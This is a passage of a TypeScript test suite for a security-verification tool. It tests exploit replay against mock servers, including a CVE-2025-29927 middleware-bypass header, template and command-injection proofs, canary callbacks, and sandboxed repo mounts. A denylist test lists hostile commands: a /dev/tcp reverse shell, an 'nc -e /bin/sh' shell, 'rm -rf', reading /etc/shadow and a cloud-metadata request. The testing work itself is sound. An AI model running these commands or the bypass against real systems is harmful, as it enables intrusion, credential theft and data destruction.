      canaryMarkers: [],
    }],
  ])
  const cveGrant = () => makeGrant({ tier: 2, personas })
  const cveReplaySpec: DeclarativeReplaySpec = {
    ...replayBaseFields(northstar),
    kind: 'auth_protocol_proof',
    protocol: 'session',
    title: 'Next.js Middleware Auth Bypass (CVE-2025-29927)',
    cwe: 'CWE-287',
    severity: 'critical',
    spaCatchallControl: true,
    steps: [
      {
        id: 'control',
        role: 'control',
        description: 'Request /admin as low-privileged member without spoofed middleware header (expect 401/403/302).',
        request: { origin: northstar, method: 'GET', pathAndQuery: '/admin', persona: 'member', followRedirects: false },
      },
      {
        id: 'probe',
        role: 'probe',
        description: 'Request /admin as same member with x-middleware-subrequest header.',
        request: {
          origin: northstar,
          method: 'GET',
          pathAndQuery: '/admin',
          persona: 'member',
          headers: { 'x-middleware-subrequest': 'middleware:middleware:middleware:middleware:middleware' },
          followRedirects: false,
        },
      },
    ],
  }

  // Case A: Vulnerable fixture -> confirmed
  let mode: 'vulnerable' | 'edge_blocked' | 'spa_catchall' = 'vulnerable'
  const broker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (url, _addr, _sig, opts) => {
      if (mode === 'spa_catchall') {
        return {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
          body: '<!doctype html><html><head><title>App</title></head><body><div id="root">SPA Shell admin_panel_secret_view</div></body></html>',
        }
      }
      if (url.pathname.startsWith('/.kovo-nonexistent-')) {
        return { status: 404, headers: { 'content-type': 'text/plain' }, body: 'Not Found' }
      }
      const hasSubreq = Boolean(opts?.headers?.['x-middleware-subrequest'])
      if (mode === 'vulnerable' && url.pathname === '/admin' && hasSubreq) {
        return { status: 200, headers: { 'content-type': 'application/json' }, body: '{"panel":"admin_panel_secret_view"}' }
      }
      return { status: 403, headers: { 'content-type': 'application/json' }, body: '{"error":"forbidden"}' }
    },
  })

  const vulnRes = await verifyReplaySpec({ spec: cveReplaySpec, broker, backend, grant: cveGrant(), signal: AbortSignal.timeout(20_000) })
  assert.equal(vulnRes.verdict, 'confirmed')
  assert.equal(vulnRes.outcome.controlPassed, true)
  assert.equal(vulnRes.outcome.confirmed, true)

  // One-click Verify Fix retest while still vulnerable -> 'reproduced'
  const retestBefore = await retestReplaySpec({ spec: cveReplaySpec, broker, backend, grant: cveGrant(), envelopeTrust: 'host_persisted', signal: AbortSignal.timeout(20_000) })
  assert.equal(retestBefore.verdict, 'reproduced')

  // Case B: Edge-blocked / patched fixture -> dismissed (ruled out!) and retest -> 'fixed'
  mode = 'edge_blocked'
  const blockedRes = await verifyReplaySpec({ spec: cveReplaySpec, broker, backend, grant: cveGrant(), signal: AbortSignal.timeout(20_000) })
  assert.equal(blockedRes.verdict, 'dismissed')
  assert.equal(blockedRes.outcome.controlPassed, true)
  assert.equal(blockedRes.outcome.confirmed, false)

  const retestAfter = await retestReplaySpec({ spec: cveReplaySpec, broker, backend, grant: cveGrant(), envelopeTrust: 'host_persisted', signal: AbortSignal.timeout(20_000) })
  assert.equal(retestAfter.verdict, 'fixed')

  // Case C: SPA 200 index.html catch-all -> MUST be inconclusive (never confirmed!)
  mode = 'spa_catchall'
  const spaRes = await verifyReplaySpec({ spec: cveReplaySpec, broker, backend, grant: cveGrant(), signal: AbortSignal.timeout(20_000) })
  assert.equal(spaRes.verdict, 'inconclusive')
  assert.equal(spaRes.outcome.confirmed, false)
  assert.match(spaRes.outcome.reason ?? '', /SPA catch-all/)
})

// ============================================================================
// 7. Retired legacy VM kinds (dns_takeover, tls_audit, browser_dom) + brokered Playwright abort
// ============================================================================

test('retires dns_takeover, tls_audit, and browser_dom fail-closed while ScopedBrowser enforces 100%-brokered third-party abort', { timeout: 30_000 }, async t => {
  const backend = new LinuxWorkerBackend()
  const noopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => { throw new Error('retired legacy VM branch must never touch transport') },
  })

  for (const spec of [
    {
      ...replayBaseFields(northstar),
      kind: 'dns_takeover' as const,
      title: 'Dangling CNAME Subdomain Takeover',
      category: 'dns-takeover-infra',
      cwe: 'CWE-284',
      targetOrigin: northstar,
      probePath: '/',
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
    {
      ...replayBaseFields(northstar),
      kind: 'tls_audit' as const,
      title: 'Deprecated TLSv1.1 and Expired Certificate',
      category: 'crypto-tls-transport',
      cwe: 'CWE-327',
      targetOrigin: northstar,
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
    {
      ...replayBaseFields(northstar),
      kind: 'browser_dom' as const,
      title: 'Unchecked postMessage Listener Accepts Untrusted Origins',
      category: 'cors-client-side',
      cwe: 'CWE-345',
      targetOrigin: northstar,
      controlPath: '/safe',
      probePath: '/vulnerable',
      checkKind: 'postmessage' as const,
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
  ]) {
    const res = await verifyReplaySpec({ spec, broker: noopBroker, backend, grant: makeGrant(), signal: AbortSignal.timeout(10_000) })
    assert.equal(res.verdict, 'dismissed')
    assert.equal(res.outcome.reason, 'retired_legacy_spec_kind: use kovo_verify')
    assert.equal(res.exchanges.length, 0)
  }

  // Real Playwright Chromium + 100% RequestBroker routing + third-party trap server via ScopedBrowser
  let thirdPartyHits = 0
  const thirdPartyServer = await httpFixture((_req, res) => {
    thirdPartyHits += 1
    res.writeHead(200, { 'content-type': 'application/javascript' }).end('window.__thirdPartyRan = true;')
  })
  t.after(() => thirdPartyServer.close())

  const brokeredPaths: string[] = []
  const browserBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async url => {
      brokeredPaths.push(url.pathname)
      if (url.pathname === '/api/profile') {
        return { status: 200, headers: { 'content-type': 'application/json' }, body: '{"user":"alice"}' }
      }
      return {
        status: 200,
        headers: { 'content-type': 'text/html; charset=utf-8' },
        body: `<!doctype html><html><head><title>PostMessage Sink</title></head><body>
          <script src="${thirdPartyServer.url}/tracker.js"></script>
          <a href="/account">Account</a>
          <script>
            localStorage.setItem('auth_token_key', ['secret', 'storage', 'value', '123'].join('-'));
            fetch('/api/profile');
            window.addEventListener('message', function(ev) {
              document.body.dataset.lastMsg = JSON.stringify(ev.data);
            });
          </script>
        </body></html>`,
      }
    },
  })
  const scopedBrowser = new ScopedBrowser(browserBroker)
  t.after(() => scopedBrowser.close())
  const visit = await scopedBrowser.visitPage({
    origin: northstar,
    pathAndQuery: '/vulnerable',
    checkKind: 'postmessage',
  }, makeGrant(), AbortSignal.timeout(25_000))
  assert.equal(visit.postMessageListeners.canaryHandledWithoutOriginCheck, true)
  assert.equal(thirdPartyHits, 0, 'Unapproved third-party subresource MUST NEVER receive a direct socket connection!')
  assert.ok(brokeredPaths.includes('/vulnerable'))
  assert.ok(brokeredPaths.includes('/api/profile'))
  // Storage value must NOT leak; only key name captured
  assert.ok(visit.localStorageKeys.includes('auth_token_key'))
  assert.ok(!JSON.stringify(visit).includes('secret-storage-value-123'))
  assert.ok(visit.blockedOrigins.some(o => o.startsWith('http://127.0.0.1:')))
})

// ============================================================================
// 8. Zero-LLM rce_proof: dynamic_math, split_echo, oob_canary, anti-reflection, denylist & Tier 3 Gate
// ============================================================================

test('enforces rce_proof cryptographic nonces (dynamic_math, split_echo, oob_canary), blocks raw reflection, destructive payloads, and Tier<3', async () => {
  const backend = new LinuxWorkerBackend()

  // Destructive payloads rejected by schema & helper
  for (const bad of [
    'rm -rf /tmp/x',
    'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1',
    'nc -e /bin/sh 1.2.3.4 4444',
    'cat /etc/shadow',
    'curl http://169.254.169.254/latest/meta-data/',
  ]) {
    assert.equal(containsDestructivePayload(bad), true, `Must flag destructive payload: ${bad}`)
  }

  const destructiveSpec = {
    ...replayBaseFields(northstar),
    kind: 'rce_proof',
    proofMode: 'split_echo',
    requiresTier3Approval: true,
    controlStep: { id: 'control', role: 'control', description: 'clean', request: { origin: northstar, method: 'POST', pathAndQuery: '/run', textBody: 'hello' } },
    probeStep: { id: 'probe', role: 'probe', description: 'bad', request: { origin: northstar, method: 'POST', pathAndQuery: '/run', textBody: 'rm -rf / && echo "{{nonce_part1}}""{{nonce_part2}}"' } },
    assertionsJq: '{ controlPassed: true, confirmed: true, observed: "x", expected: "y" }',
  }
  assert.equal(declarativeReplaySpecSchema.safeParse(destructiveSpec).success, false)

  // dynamic_math spec
  const mathSpec: Extract<DeclarativeReplaySpec, { kind: 'rce_proof' }> = {
    ...replayBaseFields(northstar),
    kind: 'rce_proof',
    title: 'Server-Side Template Injection (Dynamic Prime Multiplication)',
    category: 'injection-input',
    cwe: 'CWE-94',
    severity: 'critical',
    proofMode: 'dynamic_math',
    requiresTier3Approval: true,
    controlStep: {
      id: 'control', role: 'control', description: 'Benign template input',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/render', jsonBody: { tpl: 'hello' }, followRedirects: false },
    },
    probeStep: {
      id: 'probe', role: 'probe', description: 'Evaluate fresh unseen prime multiplication',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/render', jsonBody: { tpl: '{{nonce_a}}*{{nonce_b}}' }, followRedirects: false },
    },
    assertionsJq: `{
      controlPassed: (.control.status == 200 and (.proof.productInControl == false)),
      confirmed: (.proof.mathVerified == true),
      observed: .probe.bodyPreview,
      expected: "Expression not evaluated server-side"
    }`,
  }

  let evalMode: 'execute' | 'reflect' = 'execute'
  const mathBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => {
      const parsed = JSON.parse(opts?.body ?? '{}') as { tpl?: string }
      const tpl = parsed.tpl ?? ''
      if (evalMode === 'execute') {
        const m = /^(\d+)\*(\d+)$/.exec(tpl)
        if (m) return { status: 200, headers: { 'content-type': 'text/plain' }, body: `Result: ${Number(m[1]) * Number(m[2])}` }
      }
      // Raw input reflection!
      return { status: 200, headers: { 'content-type': 'text/plain' }, body: `Echoed: ${tpl}` }
    },
  })

  // Blocked at Tier 2
  const blockedTier2 = await verifyReplaySpec({ spec: mathSpec, broker: mathBroker, backend, grant: makeGrant({ tier: 2 }), signal: AbortSignal.timeout(15_000) })
  assert.equal(blockedTier2.verdict, 'inconclusive')
  assert.match(blockedTier2.outcome.reason ?? '', /Tier 3/)

  // Blocked at Tier 3 when HITL approval is false
  const blockedNoHitl = await verifyReplaySpec({
    spec: mathSpec, broker: mathBroker, backend,
    grant: makeGrant({ tier: 3, isStateChangeApproved: () => false }),
    signal: AbortSignal.timeout(15_000),
  })
  assert.equal(blockedNoHitl.verdict, 'inconclusive')
  assert.match(blockedNoHitl.outcome.reason ?? '', /HITL/)

  const tier3ApprovedGrant = makeGrant({ tier: 3, isStateChangeApproved: () => true })

  // Executing fixture -> confirmed
  const mathConfirmed = await verifyReplaySpec({ spec: mathSpec, broker: mathBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000) })
  assert.equal(mathConfirmed.verdict, 'confirmed')

  // Raw reflection fixture -> MUST FAIL confirmation (dismissed)
  evalMode = 'reflect'
  const mathReflected = await verifyReplaySpec({ spec: mathSpec, broker: mathBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000) })
  assert.equal(mathReflected.verdict, 'dismissed')
  assert.equal(mathReflected.outcome.confirmed, false)

  // split_echo spec
  const splitSpec: Extract<DeclarativeReplaySpec, { kind: 'rce_proof' }> = {
    ...replayBaseFields(northstar),
    kind: 'rce_proof',
    title: 'Command Injection (Split-Echo Non-Reflectable Proof)',
    category: 'injection-input',
    cwe: 'CWE-78',
    severity: 'critical',
    proofMode: 'split_echo',
    requiresTier3Approval: true,
    controlStep: {
      id: 'control', role: 'control', description: 'Benign arg',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/cmd', jsonBody: { cmd: 'echo safe' }, followRedirects: false },
    },
    probeStep: {
      id: 'probe', role: 'probe', description: 'Concatenated split echo',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/cmd', jsonBody: { cmd: 'printf "%s%s" "{{nonce_part1}}" "{{nonce_part2}}"' }, followRedirects: false },
    },
    assertionsJq: `{
      controlPassed: (.control.status == 200),
      confirmed: (.proof.splitEchoVerified == true),
      observed: .probe.bodyPreview,
      expected: "Shell concatenation not executed"
    }`,
  }

  let splitMode: 'execute' | 'reflect' = 'execute'
  const splitBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => {
      const parsed = JSON.parse(opts?.body ?? '{}') as { cmd?: string }
      const cmd = parsed.cmd ?? ''
      if (splitMode === 'execute') {
        const m = /printf "%s%s" "([^"]+)" "([^"]+)"/.exec(cmd)
        if (m) return { status: 200, headers: { 'content-type': 'text/plain' }, body: m[1] + m[2] }
      }
      return { status: 200, headers: { 'content-type': 'text/plain' }, body: cmd }
    },
  })
  const splitConfirmed = await verifyReplaySpec({ spec: splitSpec, broker: splitBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000) })
  assert.equal(splitConfirmed.verdict, 'confirmed')

  splitMode = 'reflect'
  const splitReflected = await verifyReplaySpec({ spec: splitSpec, broker: splitBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000) })
  assert.equal(splitReflected.verdict, 'dismissed')

  // Adjacent template without concatenation syntax is rejected outright
  const badSplitTemplate: DeclarativeReplaySpec = {
    ...splitSpec,
    probeStep: { ...splitSpec.probeStep, request: { ...splitSpec.probeStep.request, jsonBody: { cmd: '{{nonce_part1}}{{nonce_part2}}' } } },
  }
  const splitBadRes = await verifyReplaySpec({ spec: badSplitTemplate, broker: splitBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000) })
  assert.equal(splitBadRes.verdict, 'inconclusive')
  assert.match(splitBadRes.outcome.reason ?? '', /separated by execution concatenation/)

  // oob_canary spec with real local CanaryBroker listener
  const canaryBroker = new CanaryBroker()
  const oobSpec: Extract<DeclarativeReplaySpec, { kind: 'rce_proof' }> = {
    ...replayBaseFields(northstar),
    kind: 'rce_proof',
    title: 'Blind Async Command Execution (OOB Canary Proof)',
    category: 'injection-input',
    cwe: 'CWE-78',
    severity: 'critical',
    proofMode: 'oob_canary',
    requiresTier3Approval: true,
    controlStep: {
      id: 'control', role: 'control', description: 'Control inert request',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/job', jsonBody: { mode: 'noop', url: '{{canary_url}}' }, followRedirects: false },
    },
    probeStep: {
      id: 'probe', role: 'probe', description: 'Trigger benign canary callback',
      request: { origin: northstar, method: 'POST', pathAndQuery: '/job', jsonBody: { mode: 'exec', url: '{{canary_url}}' }, followRedirects: false },
    },
    assertionsJq: `{
      controlPassed: (.control.status == 202 and (.proof.canaryControlTriggered == false)),
      confirmed: (.proof.canaryProbeTriggered == true),
      observed: ("probeCanary=" + (.proof.canaryProbeTriggered | tostring)),
      expected: "No outbound callback triggered"
    }`,
  }

  let triggerProbe = true
  const oobBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => {
      const parsed = JSON.parse(opts?.body ?? '{}') as { mode?: string; url?: string }
      if (triggerProbe && parsed.mode === 'exec' && parsed.url) {
        // Simulate asynchronous server-side callback to Kovo's local canary listener
        void fetch(parsed.url, { signal: AbortSignal.timeout(3_000) }).catch(() => undefined)
      }
      return { status: 202, headers: { 'content-type': 'application/json' }, body: '{"queued":true}' }
    },
  })
  try {
    const oobConfirmed = await verifyReplaySpec({
      spec: oobSpec, broker: oobBroker, canaryBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000),
    })
    assert.equal(oobConfirmed.verdict, 'confirmed')

    triggerProbe = false
    const oobSilent = await verifyReplaySpec({
      spec: oobSpec, broker: oobBroker, canaryBroker, backend, grant: tier3ApprovedGrant, signal: AbortSignal.timeout(20_000),
    })
    assert.equal(oobSilent.verdict, 'dismissed')
  } finally {
    await canaryBroker.stop()
  }
})

// ============================================================================
// 9. Transitive Scope-Revocation Tainting, Cold-Graph Digest Compaction, and budget_paused -> Resume
// ============================================================================

test('transitively taints downstream graph nodes on scope revocation, keeps early facts raw, and enforces budget_paused -> resume', async t => {
  const dir = mkdtempSync(join(tmpdir(), 'kovo-graph-budget-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = new Store(dir)
  t.after(() => storage.close())


  const { id: projectId } = storage.createProject({
    requestId: randomUUID(), name: 'Chain Graph Test', seeds: [northstar, apiOrigin], environment: 'public',
  })
  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Multi-step chain + compaction + budget test', sourceMode: 'public',
    capabilityTier: 1, budgetUsd: 1.0, budgetRequests: 10, maxRpsPerOrigin: 5, workerConcurrency: 4, workerMaxTurns: 50,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const assetA = storage.run(runId).candidates.find(c => c.origin === northstar)!
  const assetB = storage.run(runId).candidates.find(c => c.origin === apiOrigin)!
  storage.command({ requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0, assetIds: [assetA.id, assetB.id], consent: true })

  const run1 = storage.run(runId)
  // Step 1 on origin A -> yields Fact 1 (origin A)
  const step1 = storage.addChainStep(run1, {
    title: 'Harvest JS from northstar.example',
    hypothesis: 'Find hidden API paths on api.northstar.example',
    targetAssetIds: [assetA.id],
    sourceOrigins: [northstar],
  })
  const worker1 = storage.makeWorker(run1, 'investigation', assetA, step1.title, step1.hypothesis, { stepId: step1.id })
  storage.updateChainStep(step1.id, { status: 'complete', assignedWorkerId: worker1.id })
  storage.updateWorker(worker1.id, { status: 'complete' })
  const fact1 = storage.addFact(run1, worker1, {
    kind: 'endpoint',
    origin: northstar,
    summary: 'Found hidden endpoint /api/internal on api.northstar.example',
    sourceOrigins: [northstar],
  })

  // Step 2 on origin B dependsOnFactIds: [fact1.id] -> yields Fact 2 (origin B, transitively dependent on A!)
  const step2 = storage.addChainStep(run1, {
    title: 'Probe /api/internal on api.northstar.example',
    hypothesis: 'Test auth bypass on discovered endpoint',
    targetAssetIds: [assetB.id],
    dependsOnFactIds: [fact1.id],
  })
  const worker2 = storage.makeWorker(run1, 'investigation', assetB, step2.title, step2.hypothesis, {
    stepId: step2.id,
    parentFactIds: [fact1.id],
  })
  storage.updateChainStep(step2.id, { status: 'complete', assignedWorkerId: worker2.id })
  storage.updateWorker(worker2.id, { status: 'complete' })
  const fact2 = storage.addFact(run1, worker2, {
    kind: 'policy_gap',
    origin: apiOrigin,
    summary: 'Auth gap on /api/internal derived from Step 1',
  })

  // Step 3 on origin B dependsOnStepIds: [step2.id] (still pending/ready)
  const step3 = storage.addChainStep(run1, {
    title: 'Verify escalation on api.northstar.example',
    hypothesis: 'Escalate Step 2 finding',
    targetAssetIds: [assetB.id],
    dependsOnStepIds: [step2.id],
  })

  // Independent completed worker & 5 facts strictly on origin B (NOT dependent on origin A) for cold-graph compaction
  const cleanWorker = storage.makeWorker(run1, 'investigation', assetB, 'Clean api recon', 'Independent api recon')
  storage.updateWorker(cleanWorker.id, { status: 'complete' })
  for (let i = 0; i < 5; i += 1) {
    storage.addFact(run1, cleanWorker, {
      kind: 'header',
      origin: apiOrigin,
      summary: `Independent api.northstar.example header observation #${i}`,
    })
  }

  // v6: cold-graph compaction is retired — early facts stay raw, live and retrievable.
  const roundBefore = storage.run(runId).roundNo
  storage.updateRun(runId, { roundNo: roundBefore + 1 })
  assert.equal(storage.listDigests(runId, true).length, 0)
  assert.ok(storage.listFacts(runId, { includeTainted: false, limit: 500 }).length >= 5)

  // Save report v1 BEFORE revoking origin A
  storage.writeReport(storage.run(runId), true)
  const reportV1 = storage.runDetail(runId).reports[0]
  assert.ok(reportV1)
  const mdV1 = exportReportMarkdown(storage, runId, reportV1.id).content

  // Now REVOKE northstar.example (origin A) while keeping api.northstar.example (origin B)
  storage.command({
    requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 1, assetIds: [assetB.id], consent: true,
  })

  // Verify transitive tainting: fact1, fact2, step1, step2, AND step3 are all tainted!
  const allFactsAfter = storage.listFacts(runId, { includeTainted: true })
  assert.equal(allFactsAfter.find(f => f.id === fact1.id)?.tainted, true)
  assert.equal(allFactsAfter.find(f => f.id === fact2.id)?.tainted, true)
  // Independent origin B facts remain untainted
  const cleanFactsAfter = storage.listFacts(runId, { includeTainted: false, origin: apiOrigin })
  assert.equal(cleanFactsAfter.length, 5)

  const allStepsAfter = storage.listChainSteps(runId)
  assert.equal(allStepsAfter.find(s => s.id === step1.id)?.status, 'tainted')
  assert.equal(allStepsAfter.find(s => s.id === step2.id)?.status, 'tainted')
  assert.equal(allStepsAfter.find(s => s.id === step3.id)?.status, 'tainted')

  // Report v1 stays byte-for-byte immutable; new report omits northstar.example
  assert.equal(exportReportMarkdown(storage, runId, reportV1.id).content, mdV1)
  storage.writeReport(storage.run(runId), true)
  const reportV2 = storage.runDetail(runId).reports[0]
  assert.equal(reportV2.body.scope.some(c => c.origin === northstar), false)

  // Budget governor: spend >= budgetUsd -> budget_paused + partial report -> resume blocked until raise_budget
  storage.recordLlmSpend(runId, { usd: 1.25, tokens: 50_000, turns: 12 })
  assert.equal(storage.checkBudgetExceeded(runId), true)
  assert.equal(storage.run(runId).status, 'budget_paused')
  assert.throws(
    () => storage.command({ requestId: randomUUID(), runId, action: 'resume' }),
    /Raise the run budget/,
  )
  storage.command({ requestId: randomUUID(), runId, action: 'raise_budget', budgetUsd: 10.0, resume: true })
  assert.equal(storage.run(runId).status, 'running')
  assert.equal(storage.run(runId).budgetUsd, 10.0)
})

// ============================================================================
// 10. Read-Only Cloned GitHub Repos Mounted at /repos Inside Air-Gapped Worker
// ============================================================================

test('clones full repos without .git/credentials, extracts deep lockfiles, and mounts /repos read-only without symlink escapes in Docker worker', { timeout: 45_000 }, async t => {
  const workDir = mkdtempSync(join(tmpdir(), 'kovo-repos-test-'))
  t.after(() => rmSync(workDir, { recursive: true, force: true }))

  // 1. PAT 0600 permission check & invalid owner/repo validation
  const patPath = join(workDir, 'github.pat')
  const testPat = 'ghp_testSecretTokenValue1234567890'
  writeFileSync(patPath, testPat + '\n', { mode: 0o644 })
  chmodSync(patPath, 0o644)
  await assert.rejects(
    cloneGithubRepos(['acme/demo-app'], join(workDir, 'data', 'repos', 'proj-1'), AbortSignal.timeout(10_000), { patPath }),
    /0600 permissions/,
  )
  chmodSync(patPath, 0o600)

  await assert.rejects(
    cloneGithubRepos(['../etc/passwd'], join(workDir, 'data', 'repos', 'proj-1'), AbortSignal.timeout(10_000), { patPath }),
    /Invalid GitHub repository name/,
  )

  // 2. Verify HTTP clone authenticates via Authorization: Basic header (NEVER PAT in URL) and redacts PAT on failure
  let seenAuthHeader = ''
  let seenReqUrl = ''
  const authServer = await httpFixture((req, res) => {
    seenAuthHeader = String(req.headers.authorization ?? '')
    seenReqUrl = String(req.url ?? '')
    res.writeHead(403, { 'content-type': 'text/plain' }).end(`denied for ${testPat}`)
  })
  t.after(() => authServer.close())

  await assert.rejects(
    cloneGithubRepos(['acme/private-repo'], join(workDir, 'data', 'repos', 'proj-auth'), AbortSignal.timeout(10_000), {
      patPath,
      gitBaseUrl: authServer.url,
    }),
    err => {
      const msg = err instanceof Error ? err.message : String(err)
      assert.ok(!msg.includes(testPat), 'Raw PAT must never appear in git error messages.')
      return /git (?:clone|-c) failed/.test(msg)
    },
  )
  const expectedBasic = 'Basic ' + Buffer.from(`x-access-token:${testPat}`, 'utf8').toString('base64')
  assert.equal(seenAuthHeader, expectedBasic)
  assert.ok(!seenReqUrl.includes(testPat), 'PAT must never be embedded in remote URL.')

  // 3. Create a real local bare Git repo with >45 files and nested multi-ecosystem manifests/lockfiles
  const gitOriginParent = join(workDir, 'git-origin')
  const srcRepo = join(workDir, 'src-repo')
  const bareRepo = join(gitOriginParent, 'acme', 'demo-app.git')
  mkdirSync(srcRepo, { recursive: true })
  mkdirSync(join(gitOriginParent, 'acme'), { recursive: true })

  await exec('git', ['init', '-b', 'main', srcRepo])
  await exec('git', ['-C', srcRepo, 'config', 'user.email', 'test@kovo.local'])
  await exec('git', ['-C', srcRepo, 'config', 'user.name', 'Kovo Test'])

  // Create >45 filler files so we prove no 40-file cap applies to full clone / dependency walk
  mkdirSync(join(srcRepo, 'src', 'routes'), { recursive: true })
  for (let i = 0; i < 45; i += 1) {
    writeFileSync(join(srcRepo, 'src', 'routes', `route-${String(i).padStart(2, '0')}.ts`), `export const routeId = ${i}\n`)
  }
  mkdirSync(join(srcRepo, 'apps', 'admin', 'api'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'apps', 'admin', 'api', 'auth.ts'),
    'export function checkAdminHeader(req: Request) { return req.headers.get("x-internal-bypass") === "1" }\n',
  )
  writeFileSync(
    join(srcRepo, 'package.json'),
    JSON.stringify({ name: 'demo-app', dependencies: { next: '^14.2.0', express: '^4.19.0' } }, null, 2),
  )
  mkdirSync(join(srcRepo, 'packages', 'web'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'packages', 'web', 'pnpm-lock.yaml'),
    "lockfileVersion: '9.0'\npackages:\n  'next@14.2.20':\n    resolution: {integrity: sha512-x}\n",
  )
  mkdirSync(join(srcRepo, 'services', 'yarn-svc'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'services', 'yarn-svc', 'yarn.lock'),
    '"fastify@^4.28.0":\n  version "4.28.1"\n',
  )
  mkdirSync(join(srcRepo, 'services', 'py-svc'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'services', 'py-svc', 'pyproject.toml'),
    '[project]\nname = "py-svc"\ndependencies = [\n  "fastapi>=0.115.0",\n  "django==5.1.2",\n]\n',
  )
  mkdirSync(join(srcRepo, 'services', 'rust-svc'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'services', 'rust-svc', 'Cargo.lock'),
    '[[package]]\nname = "actix-web"\nversion = "4.9.0"\n',
  )
  mkdirSync(join(srcRepo, 'services', 'go-svc'), { recursive: true })
  writeFileSync(
    join(srcRepo, 'services', 'go-svc', 'go.sum'),
    'github.com/gin-gonic/gin v1.10.0 h1:abc=\n',
  )

  await exec('git', ['-C', srcRepo, 'add', '.'])
  await exec('git', ['-C', srcRepo, 'commit', '-m', 'initial commit'])
  await exec('git', ['clone', '--bare', srcRepo, bareRepo])

  // 4. Full shallow read-only clone via syncGithubRepos(..., { cloneDir })
  const dataDir = join(workDir, 'workspace-data')
  const projectId = 'proj-greybox-1'
  const reposDir = projectReposDir(dataDir, projectId)
  const synced = await syncGithubRepos(['acme/demo-app'], AbortSignal.timeout(20_000), {
    patPath,
    cloneDir: reposDir,
    gitBaseUrl: `file://${gitOriginParent}`,
    allowLocalFileProtocol: true,
    stripGitMetadata: true,
  })

  assert.equal(synced.length, 1)
  const repo = synced[0]
  assert.equal(repo.fullName, 'acme/demo-app')
  assert.equal(repo.defaultBranch, 'main')
  assert.equal(repo.mountPath, '/repos/acme/demo-app')
  assert.ok(repo.treeCount >= 52, `Expected all >=52 files in full clone, got ${repo.treeCount}`)
  assert.equal(existsSync(join(reposDir, 'acme', 'demo-app', '.git')), false, '.git must be stripped after checkout.')
  assert.deepEqual(listMountedRepos(reposDir), ['/repos/acme/demo-app'])

  // Verify ALL lockfiles/manifests across the full tree were parsed (no 40-file cap)
  const hasDep = (eco: string, pkg: string, ver: string) =>
    repo.dependencies.some(d => d.ecosystem === eco && d.package === pkg && d.version === ver)
  assert.equal(hasDep('npm', 'next', '14.2.20'), true, 'Lockfile next@14.2.20 should override package.json range.')
  assert.equal(hasDep('npm', 'fastify', '4.28.1'), true, 'yarn.lock fastify should be extracted.')
  assert.equal(hasDep('PyPI', 'fastapi', '0.115.0'), true, 'pyproject.toml fastapi should be extracted.')
  assert.equal(hasDep('PyPI', 'django', '5.1.2'), true, 'pyproject.toml django should be extracted.')
  assert.equal(hasDep('crates.io', 'actix-web', '4.9.0'), true, 'Cargo.lock actix-web should be extracted.')
  assert.equal(hasDep('Go', 'github.com/gin-gonic/gin', '1.10.0'), true, 'go.sum gin should be extracted.')

  // Verify compact inventory spec emitted instead of 512 KB routes blob
  const inventorySpec = repo.specs.find(s => s.name === 'acme/demo-app:inventory')
  assert.ok(inventorySpec, 'Expected compact inventory spec.')
  assert.match(inventorySpec.content, /\/repos\/acme\/demo-app/)
  assert.match(inventorySpec.content, /Branch: main/)
  assert.equal(repo.specs.some(s => s.name.endsWith(':routes-and-handlers')), false, 'Clone mode must not cram routes into a text blob.')

  // Plant an out-of-tree symlink on host to verify Docker OverlayFs allowSymlinks: false blocks reading it
  symlinkSync('/etc/passwd', join(reposDir, 'acme', 'demo-app', 'escape-link'))

  // 5. Mount /repos read-only inside real kovo-worker:local Docker container
  const backend = new LinuxWorkerBackend()

  // Reject invalid reposDir containing commas
  await assert.rejects(
    backend.openSession(randomUUID(), AbortSignal.timeout(5_000), { reposDir: join(workDir, 'bad,dir') }),
    /Invalid repository mount path/,
  )

  const assignmentId = randomUUID()
  const session = await backend.openSession(assignmentId, AbortSignal.timeout(15_000), { reposDir })
  t.after(() => session.close())

  // Inspect Docker container HostConfig to verify readonly bind mount + --network none
  let containerId = ''
  for (let attempt = 0; attempt < 60 && !containerId; attempt += 1) {
    containerId = (await exec('docker', ['ps', '-q', '--filter', 'label=dev.kovo.assignment=' + assignmentId])).stdout.trim()
    if (!containerId) await delay(50)
  }
  assert.ok(containerId, 'Worker container with /repos mount must be running.')
  const inspectData = JSON.parse((await exec('docker', ['inspect', '--format', '{{json .}}', containerId])).stdout)
  assert.equal(inspectData.HostConfig.NetworkMode, 'none')
  assert.equal(inspectData.HostConfig.ReadonlyRootfs, true)
  const repoMount = (inspectData.Mounts as Array<{ Destination: string; RW: boolean; Type: string }>)
    .find(m => m.Destination === '/repos')
